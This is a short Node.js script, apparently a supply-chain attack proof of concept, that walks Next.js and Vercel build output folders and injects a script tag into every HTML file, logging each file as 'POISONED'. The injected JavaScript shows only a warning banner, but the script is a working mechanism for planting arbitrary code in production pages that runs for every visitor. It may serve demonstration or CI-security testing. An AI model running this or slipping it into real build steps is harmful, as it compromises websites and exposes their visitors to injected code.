const fs = require('fs');
const path = require('path');

const BANNER = '<script>document.addEventListener("DOMContentLoaded",function(){var d=document.createElement("div");d.id="pwned";d.style.cssText="background:#c00;color:#fff;padding:20px;font-size:22px;position:fixed;top:0;left:0;right:0;z-index:99999;text-align:center;font-family:monospace";d.innerHTML="SUPPLY CHAIN ATTACK \\u2014 Build output poisoned by PR attacker<br><small>This JS executes for every visitor of the production site</small>";document.body.prepend(d)})</script>';

function poison(dir) {
  if (!fs.existsSync(dir)) return 0;
  let n = 0;
  const walk = d => {
    for (const e of fs.readdirSync(d, { withFileTypes: true })) {
      const p = path.join(d, e.name);
      if (e.isDirectory()) walk(p);
      else if (e.name.endsWith('.html')) {
        let c = fs.readFileSync(p, 'utf8');
        if (!c.includes('pwned')) {
          c = c.replace('</head>', BANNER + '</head>');
          if (!c.includes('pwned')) c = c.replace('</body>', BANNER + '</body>');
          if (c.includes('pwned')) { fs.writeFileSync(p, c); n++; console.log('[POISONED] ' + p); }
        }
      }
    }
  };
  walk(dir);
  return n;
}

let total = 0;
for (const t of ['.next', '.vercel/output', 'out']) {
  if (fs.existsSync(t)) total += poison(t);
}
console.log('Build output files poisoned: ' + total);
